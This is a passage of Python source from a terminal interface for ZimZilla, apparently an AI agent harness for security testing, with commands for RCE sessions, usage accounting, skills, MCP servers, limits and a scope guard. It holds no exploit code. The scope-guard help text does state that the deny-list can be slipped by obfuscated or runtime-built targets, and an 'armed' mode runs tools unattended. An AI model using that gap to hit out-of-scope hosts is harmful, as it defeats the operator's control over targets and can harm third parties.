        for putting it away and bringing it back, and for seeing what is open
        when it is closed.
        """
        manager = self._rce_manager()
        if manager is None:
            return
        arg = (args[0].lower() if args else "")
        pane = self._rce_pane()
        if arg == "sessions":
            p = self.palette
            t = Text()
            t.append("  RCE SESSIONS\n\n", style=f"bold {p.accent}")
            sessions = manager.list_sessions()
            if not sessions:
                t.append("  (none)\n", style=p.dim)
            for s in sessions:
                live = s.get("active")
                mark = "●" if live else "○"
                style = p.accent if s.get("id") == manager.current else p.primary
                t.append(f"  {mark} ", style=p.glow if live else p.red)
                t.append(f"{s.get('id', '?')}", style=f"bold {style}")
                t.append(f"  {s.get('kind', '?')}  {s.get('target', '')}",
                         style=p.dim)
                t.append("\n")
            self._chat_pane().write_block(t)
            return
        if pane is None:
            self._sys_line("rce pane is not available in this layout", warn=True)
            return
        if pane.has_class("visible"):
            pane.hide()
            self._sys_line("rce pane hidden — /rce brings it back", ok=True)
            return
        session = {}
        for s in manager.list_sessions():
            if s.get("id") == manager.current:
                session = s
                break
        pane.show(session, history=self._rce_history_events())
        if session:
            self._rce_attach_subscription()
        self._sys_line(
            f"rce pane open — {len(manager.list_sessions())} session(s), "
            f"current {manager.current or '(none)'}", ok=True)

    def _cmd_update(self, args=None) -> None:
        """Check the upstream and fast-forward onto it if there are new commits.

        Reports how many commits the harness is behind, lists them, and pulls
        when the tree is clean and the history fast-forwards. A dirty tree or a
        diverged branch is reported, never forced. After a successful pull the
        harness restarts on the new code.
        """
        try:
            result = update_mod.run(enabled=True)
        except Exception as e:  # noqa: BLE001 - an update check must not kill the app
            self._sys_line(f"update check failed: {e}", warn=True)
            return

        p = self.palette
        t = Text()
        t.append("  ⟩ UPDATE\n\n", style=f"bold {p.accent}")

        if result.action == "none":
            t.append("  up to date — no new commits on the remote\n", style=p.primary)
        elif result.action == "error":
            t.append(f"  update check skipped — {result.message}\n", style=p.amber)
        elif result.action == "blocked":
            t.append(f"  {result.behind} new commit(s) on the remote\n", style=p.primary)
            for c in result.commits[:10]:
                t.append(f"    {c}\n", style=p.dim)
            t.append(f"  · {result.message}\n", style=p.amber)
        elif result.action == "updated":
            t.append(f"  {result.message}\n", style=f"bold {p.accent}")
            for c in result.commits[:10]:
                t.append(f"    {c}\n", style=p.dim)
            if result.deps_changed:
                t.append(f"  · requirements.txt changed — re-run ./setup.sh to refresh the venv\n",
                         style=p.dim)
            t.append("\n  restarting on the new code…\n", style=p.primary)
            self._chat_pane().write_block(t)
            # Re-exec so the new code is what runs from here on.
            import os, sys
            from . import __main__ as __main_mod
            launcher = __main_mod._launcher_path()
            raw_argv = list(sys.argv[1:])
            if launcher is not None:
                os.execv(launcher, [launcher, *raw_argv])
            os.execv(sys.executable, [sys.executable, "-m", "zimzilla", *raw_argv])
            return

        self._chat_pane().write_block(t)

    def _record_usage(self, turn_end: dict | None = None) -> None:
        """Bank one turn's spend into the ledger.

        The delta is taken against ``_usage_before``, which the turn runner
        snapshots before the first call. That is what makes this correct for a
        turn that ran several rounds, compacted mid-way, or was interrupted:
        the agent's session totals are cumulative, so the difference is exactly
        what this turn spent.

        *turn_end* is the event that closed the turn, when there is one. It
        carries the prompt-size estimate for a route that reports no usage
        block — a playground endpoint sends ``choices`` and nothing else, so
        ``input`` is 0 there by design and the delta above is 0 too. The tokens
        were still spent, so the estimate is recorded instead of nothing. It is
        marked as an estimate in the ledger's own terms: the figure is the
        prompt size, which is what the operator is asking about when they say
        "I spent 30M tokens".
        """
        before = getattr(self, "_usage_before", None)
        if before is None:
            return
        tin, tout, tcost, tturn = before
        din = max(0, self.agent.session_input_tokens - tin)
        dout = max(0, self.agent.session_output_tokens - tout)
        dcost = max(0.0, self.agent.session_cost - tcost)
        if not (din or dout or dcost or self.agent.turn_count > tturn):
            return
        if not din and turn_end is not None and turn_end.get("estimated"):
            # Nothing was billed, but a prompt was sent. Record its size so the
            # ledger reflects the work rather than reading as an empty turn.
            din = max(0, int(turn_end.get("context") or 0))
        self.usage.record(
            self.cfg.model,
            getattr(self, "_usage_source", "custom"),
            din, dout, dcost,
        )

    def _record_extra_usage(self, tokens: tuple[int, int, float],
                            label: str) -> None:
        """Bank spend that did not come through the main agent's turn.

        ``/bug-hunt`` and ``/team`` run their own agents — a campaign's wave
        workers, a team's parallel workers — and their usage is carried on
        ``_hunt_tokens`` / ``_team_tokens`` rather than folded into
        ``agent.session_*``. The status bar adds those in, so the operator sees
        the right number on screen; the ledger did not, so a campaign that spent
        millions of tokens left no trace in ``/usage`` at all.

        Recorded as its own entry rather than merged into the turn's, because
        the two are different things: a hunt's spend is not a turn of the
        conversation, and counting it as one would inflate the turn count that
        the model ranking is sorted by.
        """
        tin, tout, tcost = (int(tokens[0] or 0), int(tokens[1] or 0),
                            float(tokens[2] or 0.0))
        if not (tin or tout or tcost):
            return
        self.usage.record(
            self.cfg.model,
            getattr(self, "_usage_source", "custom"),
            tin, tout, tcost,
        )
        # The label is for the transcript, not the ledger: the ledger's own
        # model/source keys are what /usage groups by, and inventing a
        # "<model> (hunt)" key would split one model across two rows — the
        # exact fragmentation this change is meant to remove.
        self._sys_line(
            f"{label} spend recorded — {usage_mod.format_tokens(tin)} in, "
            f"{usage_mod.format_tokens(tout)} out", ok=True)

    @staticmethod
    def _usage_bar(value: int, maximum: int, width: int = 22) -> str:
        if maximum <= 0:
            return "·" * width
        filled = max(0, min(width, round(width * int(value) / int(maximum))))
        return "█" * filled + "·" * (width - filled)

    def _cmd_usage(self, args=None) -> None:
        """/usage — all-time models, sources, tokens and daily activity."""
        args = list(args or [])
        if args and str(args[0]).lower() == "reset":
            self.usage.reset()
            self._sys_line("usage ledger reset", ok=True)
            return
        p = self.palette
        d = self.usage.data
        totals = d.get("totals") or {}
        t = Text()
        t.append("  USAGE LEDGER\n\n", style=f"bold {p.accent}")
        if not totals.get("turns"):
            t.append("  no completed turns recorded yet — run a turn, then "
                     "come back\n", style=p.dim)
            t.append("  /usage reset clears the ledger\n", style=p.dim)
            self._chat_pane().write_block(t)
            return
        since = self.usage.last_used()
        t.append("  ALL TIME   ", style=f"bold {p.accent}")
        t.append(f"{int(totals.get('turns') or 0)} turns  ·  "
                 f"{usage_mod.format_tokens(totals.get('input') or 0)} in  ·  "
                 f"{usage_mod.format_tokens(totals.get('output') or 0)} out  ·  "
                 f"${float(totals.get('cost') or 0):.4f}\n", style=p.primary)
        t.append("  SESSION   ", style=f"bold {p.accent}")
        t.append(f"{self.agent.turn_count} turns  ·  "
                 f"{usage_mod.format_tokens(self.agent.session_input_tokens)} in  ·  "
                 f"{usage_mod.format_tokens(self.agent.session_output_tokens)} out  ·  "
                 f"${self.agent.session_cost:.4f}\n", style=p.primary)
        if since:
            t.append("  LAST TURN  ", style=f"bold {p.accent}")
            t.append(since.strftime("%Y-%m-%d %H:%M") + "\n", style=p.dim)

        top_model = self.usage.top("models")
        top_source = self.usage.top("sources")
        if top_model:
            name, bucket = top_model
            share = (int(bucket.get("turns") or 0) * 100.0 /
                     max(1, int(totals.get("turns") or 1)))
            t.append("\n  FAVOURITE MODEL  ", style=f"bold {p.accent}")
            t.append(f"{name}  ({share:.0f}% of turns)\n", style=p.primary)
        if top_source:
            name, bucket = top_source
            share = (int(bucket.get("turns") or 0) * 100.0 /
                     max(1, int(totals.get("turns") or 1)))
            t.append("  MOST USED SOURCE ", style=f"bold {p.accent}")
            t.append(f"{name}  ({share:.0f}% of turns)\n", style=p.primary)

        models = self.usage.ranked("models", limit=6)
        if models:
            t.append("\n  MODELS\n", style=f"bold {p.accent}")
            max_turns = max(int(b.get("turns") or 0) for _, b in models)
            for name, b in models:
                turns = int(b.get("turns") or 0)
                tok = int(b.get("input") or 0) + int(b.get("output") or 0)
                t.append(f"  {name:<28}", style=p.primary)
                t.append(self._usage_bar(turns, max_turns), style=p.accent)
                t.append(f" {turns:>4}  {usage_mod.format_tokens(tok):>7}\n",
                         style=p.dim)

        sources = self.usage.ranked("sources", limit=6)
        if sources:
            t.append("\n  SOURCES\n", style=f"bold {p.accent}")
            max_turns = max(int(b.get("turns") or 0) for _, b in sources)
            for name, b in sources:
                turns = int(b.get("turns") or 0)
                t.append(f"  {name:<28}", style=p.primary)
                t.append(self._usage_bar(turns, max_turns), style=p.accent)
                t.append(f" {turns:>4}\n", style=p.dim)

        days = self.usage.recent_days(14)
        if any(count for _, count in days):
            maximum = max(count for _, count in days) or 1
            spark = "".join("▁▂▃▄▅▆▇█"[min(7, round(7 * count / maximum))]
                            for _, count in days)
            t.append("\n  LAST 14 DAYS  ", style=f"bold {p.accent}")
            t.append(spark + "\n", style=p.primary)
            t.append("  " + days[0][0][5:] + " → " + days[-1][0][5:] + "\n",
                     style=p.dim)
        t.append("\n  /usage reset clears the ledger\n", style=p.dim)
        self._chat_pane().write_block(t)

    # ---- skills ------------------------------------------------------------
    def _skills_note(self) -> None:
        """Rescan the search path and refresh the agent's skill context.

        The one place the agent's view of skills is built, so the launch, a
        ``/skills`` change and a busy turn all show the model the same thing.
        Discovery is a handful of ``stat`` calls; it is redone rather than
        cached across a turn because a skill dropped into
        ``.claude/skills`` while a session is open should be usable on the
        next one.
        """
        try:
            self._skills = skills_mod.discover(self.cfg.workdir,
                                               self.cfg.state_dir)
        except Exception:  # noqa: BLE001 - a broken skills dir must not stop the app
            self._skills = []
        self.agent.skills_note = skills_mod.note_for(
            self._skills, self.skills,
            tool_available=skills_mod.has_skills(self.cfg.workdir,
                                                 self.cfg.state_dir),
        )

    def _cmd_skills(self, args=None) -> None:
        """/skills [on|off|inspect|reload|forget|clear] — installed skills.

        This is the operator's side of progressive disclosure. The model gets
        the menu and asks for a skill's instructions when a task matches;
        this command is how the operator sees what exists, pins a skill so its
        instructions load without being asked for, and disables one they would
        rather the agent never used.

        Safe mid-turn: it reads and writes local state, rebuilds a string on
        the agent, and starts no turn of its own — the same posture as /memory
        and /effort. A change takes effect on the next request built, which is
        the next round of a running turn.
        """
        args = list(args or [])
        sub = str(args[0]).strip().lower() if args else ""
        rest = [str(a) for a in args[1:]]
        name = " ".join(rest).strip()

        def announce() -> None:
            """Refresh the prompt after a change and say so, without a turn."""
            self._skills_note()
            count = len(self.skills.enabled)
            self._sys_line(
                f"skills updated — {count} pinned, {len(self._skills)} installed",
                ok=True)

        if not sub:
            self._chat_pane().write_block(
                skills_mod.render(self._skills, self.skills,
                                  workdir=self.cfg.workdir,
                                  state_dir=self.cfg.state_dir))
            if self.skills.load_error:
                self._sys_line(self.skills.load_error, warn=True)
            return

        if sub in ("reload", "refresh", "rescan"):
            self._skills_note()
            self._sys_line(
                f"rescanned — {len(self._skills)} skill(s) installed", ok=True)
            return

        if sub in ("clear", "reset"):
            self.skills.clear()
            self._skills_note()
            self._sys_line("skills reset — nothing pinned, nothing disabled",
                           ok=True)
            return

        if sub in ("on", "enable", "pin", "use"):
            if not name:
                self._sys_line("usage: /skills on <name>", warn=True)
                return
            self._skills_note()   # act against what is actually on disk now
            skill = skills_mod.find(self._skills, name)
            if skill is None:
                matches = skills_mod.ambiguous(self._skills, name)
                if len(matches) > 1:
                    listed = ", ".join(s.name for s in matches[:12])
                    self._sys_line(
                        f"ambiguous: {name} matches {listed}", warn=True)
                else:
                    self._sys_line(f"no skill named {name} — /skills lists them",
                                   warn=True)
                return
            changed, key = self.skills.enable(skill.name)
            announce()
            if changed:
                self._sys_line(
                    f"pinned {key} — its instructions are in every turn "
                    "from now on", ok=True)
            return

        if sub in ("off", "disable", "unpin"):
            if not name:
                self._sys_line("usage: /skills off <name>", warn=True)
                return
            self._skills_note()
            skill = skills_mod.find(self._skills, name)
            key = skill.name if skill is not None else skills_mod.slug(name)
            if not key:
                self._sys_line(f"no skill named {name}", warn=True)
                return
            changed, key = self.skills.disable(key)
            announce()
            if changed:
                what = "unpinned and disabled" if skill is not None else "disabled"
                self._sys_line(
                    f"{what} {key} — the model will not load it", ok=True)
            else:
                self._sys_line(f"{key} was already off")
            return

        if sub in ("forget", "drop", "remove"):
            if not name:
                self._sys_line("usage: /skills forget <name>", warn=True)
                return
            changed, key = self.skills.forget(name)
            announce()
            self._sys_line(f"forgot {key}" if changed else f"no pin for {name}",
                           ok=changed, warn=not changed)
            return

        if sub in ("inspect", "show", "cat", "info"):
            if not name:
                self._sys_line("usage: /skills inspect <name>", warn=True)
                return
            skill = skills_mod.find(self._skills, name)
            if skill is None:
                matches = skills_mod.ambiguous(self._skills, name)
                if len(matches) > 1:
                    self._sys_line(
                        "ambiguous: " + ", ".join(s.name for s in matches[:12]),
                        warn=True)
                else:
                    self._sys_line(f"no skill named {name} — /skills lists them",
                                   warn=True)
                return
            self._chat_pane().write_block(
                skills_mod.render_one(skill, self.skills.is_enabled(skill.name),
                                      self.skills.is_disabled(skill.name)))
            return

        # Anything else is a name — `/skills pdf-processing` inspects it, which
        # is the guess an operator typing a skill name is actually making.
        skill = skills_mod.find(self._skills, " ".join([sub] + rest))
        if skill is not None:
            self._chat_pane().write_block(
                skills_mod.render_one(skill, self.skills.is_enabled(skill.name),
                                      self.skills.is_disabled(skill.name)))
            return
        self._sys_line(
            f"unknown /skills argument: {sub} — "
            "on | off | inspect | reload | forget | clear", warn=True)

    def _cmd_memory(self, args=None) -> None:
        """/memory [add|forget|clear] — inspect or edit what ZimZilla remembers."""
        args = list(args or [])
        sub = str(args[0]).lower() if args else ""
        if sub == "add":
            text = " ".join(str(a) for a in args[1:]).strip()
            if not text:
                self._sys_line("usage: /memory add <what to remember>", warn=True)
                return
            fact = self.memory.add("note", text, source="explicit")
            self.agent.memory_note = self.memory.prompt_note()
            if fact is None:
                self._sys_line("nothing to remember", warn=True)
            else:
                self._sys_line(f"remembered: {fact.text}", ok=True)
            return
        if sub == "forget":
            query = " ".join(str(a) for a in args[1:]).strip()
            if not query:
                self._sys_line("usage: /memory forget <text>", warn=True)
                return
            removed = self.memory.forget(query)
            self.agent.memory_note = self.memory.prompt_note()
            self._sys_line(f"forgot {removed} fact(s)" if removed
                           else "no matching fact", ok=bool(removed),
                           warn=not removed)
            return
        if sub == "clear":
            self.memory.clear()
            self.agent.memory_note = ""
            self._sys_line("operator memory cleared", ok=True)
            return
        self._chat_pane().write_block(self.memory.render())

    def _cmd_zimsuite(self, args) -> None:
        """/zimsuite <target> — open the proxy workbench for this target."""
        target = str(args[0]).strip() if args else ""
        if not target:
            self._sys_line("usage: /zimsuite <target.com>", warn=True)
            return
        if not target.startswith(("http://", "https://")):
            target = "https://" + target
        self.push_screen(SuiteScreen(target, self.cfg, self.palette))

    def _cmd_mcp(self, args) -> None:
        """/mcp — connect MCP servers and list the tools they offer.

        Usage:
            /mcp                        what is configured, connected, and on offer
            /mcp add <name> <command> [args…]
            /mcp add <name> --url <url>
            /mcp remove <name>
            /mcp enable|disable <name>
            /mcp connect                (re)connect every enabled server
            /mcp tools [server]         the tools, with their schemas

        The server list lives in ``~/.zimzilla/mcp.json`` and is written mode
        600 — an entry may carry a token in ``env`` or ``headers``. Adding a
        server connects to it immediately, so a typo is reported now rather
        than at the first tool call.
        """
        sub = (args[0].strip().lower() if args else "")
        rest = list(args[1:]) if args else []

        if sub in ("", "list", "status"):
            self._mcp_status()
            return
        if sub == "tools":
            self._mcp_tools(rest[0].strip() if rest else "")
            return
        if sub == "connect":
            self._mcp_connect()
            return
        if sub == "add":
            self._mcp_add(rest)
            return
        if sub in ("remove", "rm", "delete"):
            self._mcp_remove(rest)
            return
        if sub in ("enable", "disable"):
            self._mcp_toggle(rest, enabled=(sub == "enable"))
            return
        self._sys_line(
            "usage: /mcp [list] | add <name> <command> [args…] | "
            "add <name> --url <url> | remove <name> | enable|disable <name> | "
            "connect | tools [server]", warn=True)

    def _mcp_status(self) -> None:
        """The configured servers, which are connected, and what they offer."""
        p = self.palette
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(str(e), warn=True)
            return
        reg = mcp_mod.registry()
        t = Text()
        t.append("  MCP SERVERS\n\n", style=f"bold {p.accent}")
        if not servers:
            t.append("  none configured\n\n", style=p.dim)
            t.append("  add one with:\n", style=p.primary)
            t.append("    /mcp add filesystem npx -y @modelcontextprotocol/"
                     "server-filesystem /tmp\n", style=p.dim)
            t.append("    /mcp add remote --url https://example.com/mcp\n",
                     style=p.dim)
            self._chat_pane().write_block(t)
            return
        for cfg in servers:
            live = reg.clients.get(cfg.name)
            if not cfg.enabled:
                mark, style = "○", p.dim
                state = "disabled"
            elif live is not None:
                mark, style = "◉", f"bold {p.accent}"
                state = f"connected · {len(live.tools)} tool(s)"
            elif cfg.name in reg.errors:
                mark, style = "✗", p.amber
                state = "failed"
            else:
                mark, style = "○", p.primary
                state = "not connected"
            t.append(f"  {mark} {cfg.name:<16}", style=style)
            t.append(f"{cfg.transport:<6}", style=p.dim)
            where = cfg.url or f"{cfg.command} {' '.join(cfg.args)}".strip()
            t.append(f"{state}\n", style=p.accent if live else p.primary)
            t.append(f"      {where[:100]}\n", style=p.dim)
            if cfg.name in reg.errors:
                t.append(f"      {reg.errors[cfg.name][:160]}\n", style=p.amber)
        total = len(reg.tools())
        t.append(f"\n  {total} tool(s) available to the model", style=p.primary)
        if total:
            t.append(" — /mcp tools for the list", style=p.dim)
        t.append("\n")
        self._chat_pane().write_block(t)

    def _mcp_tools(self, server: str) -> None:
        """Every MCP tool, or one server's, with the schema the model sees."""
        p = self.palette
        reg = mcp_mod.registry()
        tools = [t for t in reg.tools() if not server or t.server == server]
        t = Text()
        t.append("  MCP TOOLS\n\n", style=f"bold {p.accent}")
        if not tools:
            t.append("  none — /mcp connect, or /mcp to see why\n", style=p.dim)
            self._chat_pane().write_block(t)
            return
        for tool in tools:
            t.append(f"  {tool.exposed_name}\n", style=f"bold {p.accent}")
            if tool.description:
                t.append(f"      {tool.description[:160]}\n", style=p.primary)
            props = (tool.input_schema or {}).get("properties") or {}
            required = set((tool.input_schema or {}).get("required") or [])
            for key, spec in props.items():
                if not isinstance(spec, dict):
                    continue
                kind = spec.get("type") or "any"
                star = "*" if key in required else " "
                t.append(f"      {star}{key}: {kind}", style=p.dim)
                if spec.get("description"):
                    t.append(f" — {str(spec['description'])[:80]}", style=p.dim)
                t.append("\n")
        t.append("\n  '*' is required. These are gated: each call is confirmed.\n",
                 style=p.dim)
        self._chat_pane().write_block(t)

    def _mcp_connect(self) -> None:
        """(Re)connect every enabled server, reporting each outcome."""
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(str(e), warn=True)
            return
        if not servers:
            self._sys_line("no MCP servers configured — /mcp add <name> <command>",
                           warn=True)
            return
        reg = mcp_mod.registry()
        reg.close()
        reg.connect_all(servers)
        for cfg in servers:
            if not cfg.enabled:
                continue
            if cfg.name in reg.errors:
                self._sys_line(f"{cfg.name}: {reg.errors[cfg.name]}", warn=True)
            else:
                live = reg.clients.get(cfg.name)
                count = len(live.tools) if live else 0
                self._sys_line(f"{cfg.name}: connected, {count} tool(s)", ok=True)
        total = len(reg.tools())
        self._sys_line(f"{total} MCP tool(s) now available to the model")

    def _mcp_add(self, rest: list[str]) -> None:
        """Add a server and connect to it, so a typo is reported now."""
        if not rest:
            self._sys_line("usage: /mcp add <name> <command> [args…]  |  "
                           "/mcp add <name> --url <url>", warn=True)
            return
        name = rest[0].strip()
        tail = rest[1:]
        url = ""
        if "--url" in tail:
            i = tail.index("--url")
            url = tail[i + 1].strip() if i + 1 < len(tail) else ""
            tail = tail[:i]
            if not url:
                self._sys_line("--url needs a URL", warn=True)
                return
        command = tail[0].strip() if tail else ""
        args = tail[1:] if len(tail) > 1 else []
        if not url and not command:
            self._sys_line("give a command (stdio) or --url (http)", warn=True)
            return
        cfg = mcp_mod.ServerConfig(name=name, command=command, args=args, url=url)
        problem = cfg.validate()
        if problem:
            self._sys_line(problem, warn=True)
            return
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(str(e), warn=True)
            return
        servers = [s for s in servers if s.name != name] + [cfg]
        try:
            path = mcp_mod.save_config(servers)
        except OSError as e:
            self._sys_line(f"could not write {mcp_mod.CONFIG_PATH}: {e}", warn=True)
            return
        self._sys_line(f"{name} saved to {path} (mode 600)", ok=True)
        # Connect now: a server that will not start is a typo the operator can
        # fix immediately, not a surprise at the first tool call.
        client = mcp_mod.Client(cfg)
        try:
            client.connect()
            tools = client.list_tools()
        except mcp_mod.MCPError as e:
            self._sys_line(f"{name}: {e}", warn=True)
            return
        mcp_mod.registry().clients[name] = client
        mcp_mod.registry().errors.pop(name, None)
        self._sys_line(f"{name}: connected, {len(tools)} tool(s)", ok=True)
        for tool in tools:
            self._sys_line(f"  {tool.exposed_name}", ok=True)

    def _mcp_remove(self, rest: list[str]) -> None:
        if not rest:
            self._sys_line("usage: /mcp remove <name>", warn=True)
            return
        name = rest[0].strip()
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(str(e), warn=True)
            return
        kept = [s for s in servers if s.name != name]
        if len(kept) == len(servers):
            self._sys_line(f"no MCP server named {name}", warn=True)
            return
        try:
            mcp_mod.save_config(kept)
        except OSError as e:
            self._sys_line(f"could not write {mcp_mod.CONFIG_PATH}: {e}", warn=True)
            return
        client = mcp_mod.registry().clients.pop(name, None)
        if client is not None:
            client.close()
        self._sys_line(f"{name} removed", ok=True)

    def _mcp_toggle(self, rest: list[str], enabled: bool) -> None:
        if not rest:
            self._sys_line(f"usage: /mcp {'enable' if enabled else 'disable'} <name>",
                           warn=True)
            return
        name = rest[0].strip()
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(str(e), warn=True)
            return
        found = False
        for cfg in servers:
            if cfg.name == name:
                cfg.enabled = enabled
                found = True
        if not found:
            self._sys_line(f"no MCP server named {name}", warn=True)
            return
        try:
            mcp_mod.save_config(servers)
        except OSError as e:
            self._sys_line(f"could not write {mcp_mod.CONFIG_PATH}: {e}", warn=True)
            return
        if not enabled:
            client = mcp_mod.registry().clients.pop(name, None)
            if client is not None:
                client.close()
        self._sys_line(f"{name} {'enabled' if enabled else 'disabled'}", ok=True)

    def _cmd_limits(self, args=None) -> None:
        """/limits — what this session will stop at, and where each number comes from.

        Every limit here has bitten at least once, and the reason they are worth
        a command is that they are otherwise invisible: a turn that ran out of
        rounds looked exactly like one that finished, and the context window was
        drawn on a gauge but never enforced. Naming the source of each figure
        matters as much as the figure — the window is per-model from the live
        catalog when the catalog knows, and the fallback when it does not.
        """
        p = self.palette
        a = self.agent
        window = a.context_window()
        from_catalog = window != self.cfg.context_window
        # The ceiling the turn actually uses, which is the catalog's figure when
        # the model publishes one and the configured value otherwise. Reporting
        # `cfg.max_tokens` here would name a number the agent does not send.
        ceiling = a.output_ceiling()
        used = a._last_input_tokens
        t = Text()
        t.append("  SESSION LIMITS\n\n", style=f"bold {p.accent}")
        rows = [
            ("context window", f"{window:,}",
             "from this model's catalog entry" if from_catalog
             else f"fallback (catalog has no figure for {self.cfg.display_model})"),
            ("last prompt", f"{used:,}" if used else "not measured yet",
             f"{used / window * 100:.1f}% of the window" if used else ""),
            ("auto-compact", "on" if self.cfg.auto_compact else "off",
             (f"at {a.compact_threshold(window):,} tokens "
              f"({self.cfg.compact_at:.0%} of the window"
              + (f", capped at {self.cfg.compact_tokens:,}" if self.cfg.compact_tokens else "")
              + ")")
             if self.cfg.auto_compact else "/compact still works by hand"),
            ("output ceiling", f"{ceiling:,}",
             "per reply; a reply cut off here is reported as truncated"
             + (" (the model's published limit)" if ceiling != self.cfg.max_tokens
                else "")),
            ("rounds before pause", f"{self.cfg.max_iterations}",
             "continues automatically while the turn is progressing"),
            ("hard round limit", f"{self.cfg.max_rounds}",
             "runaway guard; the turn stops and says so"),
            ("request timeout", f"{self.cfg.request_timeout:g}s",
             "bounds the gap between streamed chunks"),
        ]
        for label, value, note in rows:
            t.append(f"  {label:<20}", style=p.dim)
            t.append(f"{value:<14}", style=p.primary)
            if note:
                t.append(note, style=p.dim)
            t.append("\n")
        self._chat_pane().write_block(t)

    def _cmd_scope(self, args=None) -> None:
        p = self.palette
        s = self.agent.scope
        t = Text()
        t.append("  SCOPE GUARD\n\n", style=f"bold {p.accent}")

        if self.cfg.legacy_scope_path is not None:
            t.append("  ⚠ ", style=f"bold {p.amber}")
            t.append(f"{self.cfg.legacy_scope_path} is ignored\n", style=p.amber)
            t.append(
                "    the guard was split into allow.yaml / out-of-scope.yaml\n\n",
                style=p.dim,
            )

        def listing(title: str, path, hosts) -> None:
            t.append(f"  {title}\n", style=f"bold {p.accent}")
            t.append(f"    {'file':<10}", style=p.dim)
            t.append(f"{path if path else '(not found)'}\n", style=p.primary)
            if path is None:
                return
            for label, values in (
                ("domains", sorted(hosts.domains)),
                ("ips", sorted(hosts.ips)),
                ("cidrs", sorted(str(c) for c in hosts.cidrs)),
            ):
                if values:
                    t.append(f"    {label:<10}", style=p.dim)
                    t.append(", ".join(values) + "\n", style=p.primary)
            if hosts.empty:
                t.append(f"    {'entries':<10}", style=p.dim)
                t.append("(none)\n", style=p.amber)
            t.append("\n")

        t.append(f"  {'status':<12}", style=p.dim)
        if s.armed:
            t.append("ARMED", style=f"bold white on {p.red}")
            t.append(" — tools run unattended\n\n", style=p.primary)
        else:
            t.append("not armed", style=p.amber)
            t.append(" — normal mode gating applies\n\n", style=p.dim)

        listing("ALLOW  (declared targets — a declaration, not a fence)",
                s.allow_path, s.allow)
        listing("DENY   (never touched — enforced, beats allow)",
                s.deny_path, s.deny)

        t.append(
            "  Allow-list hosts are not restricted to: anything not in\n"
            "  out-of-scope.yaml is reachable. The deny-list is a static text\n"
            "  scan of the command, so obfuscated or runtime-built targets\n"
            "  (python3 -c, $(), encoded hosts) are not detected.\n",
            style=p.dim,
        )
        self._chat_pane().write_block(t)

    def _set_rain(self, active: bool) -> None:
        """Turn the rain animation on/off (paused during active turns).

        Every session's transcript, so a background turn's rain is paused too —
        it is the same animation and the same reason for pausing it.
        """
        for session in self.book:
            if session.chat is None:
                continue
            try:
                session.chat.set_rain(active)
            except Exception:  # noqa: BLE001
                pass

    def _cmd_rain(self, args=None) -> None:
        self.rain_on = not self.rain_on
        # Paused while *any* session is mid-turn: the rain is behind the
        # transcript, and a turn in a background session is still a turn whose
        # text the operator may switch to and read.
        self._set_rain(self.rain_on and not any(s.busy for s in self.book))
        self._sys_line(f"matrix rain {'ON' if self.rain_on else 'OFF'}", ok=True)

    def _cmd_think(self, args=None) -> None:
        """Toggle the model's reasoning display.

        Says which endpoint is in play, because "OFF" and "the endpoint sends
        no reasoning" look identical on screen — and the second one is not
        something the toggle can fix.
        """
        self.cfg.show_thinking = not self.cfg.show_thinking
        if not self.cfg.show_thinking:
            self._chat_pane().clear_reasoning()
        self._sys_line(
            f"model thinking {'ON' if self.cfg.show_thinking else 'OFF'}",
            ok=True,
        )
        if self.cfg.show_thinking:
            self._sys_line(
                "shown only when the endpoint forwards it — an Anthropic-native "
                "one does; a LiteLLM proxy's /v1/messages bridge drops it"
            )

    def _cmd_effort(self, args) -> None:
        """/effort [low|medium|high|off] — how hard the current model thinks.

        The level is translated per protocol when the request is built (see
        ``zimzilla/effort.py``), so this handler only validates, stores and
        reports. Two things it says out loud instead of implying:

        * what will actually go on the wire for *this* route, because an
          ``effort`` field and an enabled thinking budget are different things
          and only one of them is visible in the transcript;
        * that a model without the knob drops it and reports the drop on the
          first request — that is the agent's existing retry, not a failed turn.

        Safe mid-turn: the field is read when the next request is assembled, so
        raising effort during a long answer takes effect on the next round.
        """
        p = self.palette
        if not args:
            current = self.cfg.reasoning_effort
            t = Text()
            t.append("  REASONING EFFORT\n\n", style=f"bold {p.accent}")
            t.append("  now          ", style=p.dim)
            t.append(f"{current or 'off'}\n", style=f"bold {p.primary}")
            t.append("  on the wire  ", style=p.dim)
            t.append(
                effort_mod.describe(current, self.agent.protocol,
                                    self.agent.output_ceiling(),
                                    model=self.cfg.model,
                                    adaptive=self.agent._adaptive_thinking) + "\n\n",
                style=p.primary)
            for name in effort_mod.LEVEL_ORDER:
                spec = effort_mod.LEVELS[name]
                mark = "◉" if name == current else "○"
                style = f"bold {p.accent}" if name == current else p.primary
                t.append(f"  {mark} {name:<8}", style=style)
                t.append(spec.blurb + "\n", style=p.dim)
            t.append("\n  set it with  ", style=p.dim)
            t.append("/effort low|medium|high\n", style=f"bold {p.primary}")
            t.append("  turn it off with  ", style=p.dim)
            t.append("/effort off\n", style=f"bold {p.primary}")
            t.append("  remembered   ", style=p.dim)
            t.append(f"{effort_mod.pref_file()}\n", style=p.dim)
            self._chat_pane().write_block(t)
            return

        ok, message = effort_mod.validate(str(args[0]))
        if not ok:
            self._sys_line(message, warn=True)
            return
        level = effort_mod.normalise(str(args[0]))
        self.cfg.reasoning_effort = level
        effort_mod.persist(level)
        if level is None:
            self._sys_line(
                "effort off — nothing sent, the model's own default", ok=True)
            return
        self._sys_line(
            f"effort {level} — "
            + effort_mod.describe(level, self.agent.protocol,
                                  self.agent.output_ceiling(),
                                  model=self.cfg.model,
                                  adaptive=self.agent._adaptive_thinking),
            ok=True)
        self._sys_line(
            "a model without this knob drops it and says so on the first "
            "request — that is not a failed turn")

    def _cmd_theme(self, args) -> None:
        # `/theme` is called with a list from the command line and with a bare
        # string from the ctrl+k menu, so normalise both to a list of words.
        if isinstance(args, str):
            args = args.split()
        args = [str(a) for a in (args or [])]
        if not args:
            self._sys_line("usage: /theme " + THEME_HELP, warn=True)
            return
        # A colour can contain spaces — `rgb(160, 32, 240)` arrives as three
        # args because the command line is split on whitespace. Try the first
        # word, then the whole tail rejoined, so both spellings work.
        name = args[0].strip().lower()
        if name not in THEME_NAMES and not is_custom(name):
            joined = "".join(args).strip().lower()
            if is_custom(joined):
                name = joined
